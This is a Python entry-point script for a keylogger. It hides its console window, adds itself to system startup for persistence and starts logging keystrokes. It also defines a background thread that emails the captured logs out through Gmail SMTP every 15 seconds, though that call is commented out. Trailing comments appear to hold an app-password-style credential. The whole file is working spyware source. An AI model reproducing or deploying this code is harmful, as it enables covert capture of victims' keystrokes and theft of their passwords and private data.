from utils import hide_console
from logger import start_logger
from persistence import add_to_startup
#from exfil import send_log_via_mailslurp
from smtpkey import send_log_via_gmail

# Optional scheduler
import threading
import time


def schedule_email_exfil(interval=15):  # every 1.40 minute
    
    def loop():
        while True:
            try:
               # send_log_via_mailslurp()
                send_log_via_gmail()
            except Exception as e:
                print(f"[!] Failed to send logs: {e}")
            time.sleep(interval)

    # run in a background daemon thread
    thread = threading.Thread(target=loop, daemon=True)
    thread.start()

def main():
    hide_console()
    add_to_startup()
    #schedule_email_exfil(interval=15)
    start_logger()
    

if __name__ == "__main__":
    main()


#wari qkjz gzxk wqge keylogger

#qxum yhxn llxa cpzx python